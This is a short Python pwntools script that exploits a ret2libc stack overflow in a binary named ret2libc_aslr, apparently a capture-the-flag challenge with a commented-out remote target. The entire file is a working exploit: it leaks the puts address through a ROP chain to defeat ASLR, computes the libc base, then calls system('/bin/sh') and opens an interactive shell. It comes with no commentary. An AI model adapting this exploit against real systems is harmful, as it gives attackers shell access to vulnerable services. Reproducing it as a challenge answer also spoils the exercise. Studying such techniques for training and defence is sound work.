#!/usr/bin/env python3 
from pwn import * 

context.binary =elf=ELF("./ret2libc_aslr",checksec=False)
libc =ELF('libc.so.6',checksec=False)

p = process(elf.path)
#p = remote("offsec.m0lecon.it", 13534)

offset_rip = 72 
ret_align = 0x000000000040101a

puts_plt = elf.plt['puts']
puts_got = elf.got['puts']
main_addr = elf.sym.main

payload1 = flat(
    b"A" * offset_rip,
    p64(elf.sym.pop_rdi_ret),
    p64(puts_got),
    p64(puts_plt),
    p64(main_addr)
)
p.recvuntil(b"Tell me your wish: ")
p.sendline(payload1)
p.recvuntil(b"The stars have spoken!\n")
leak = p.recvline().strip()
leak_puts = u64(leak.ljust(8,b"\x00"))
log.info(f"leaked address = {leak_puts:#x}")

libc.address = leak_puts - libc.sym['puts']
log.info(f"base address = {libc.address:#x}")

binish = next(libc.search(b"/bin/sh\x00"))
system_addr = libc.sym['system']

p.recvuntil(b"Tell me your wish: ")

stage2 = flat(
    b"a" * offset_rip,
    p64(ret_align),
    p64(elf.sym.pop_rdi_ret),
    p64(binish),
    p64(system_addr)
)

p.sendline(stage2)
p.interactive()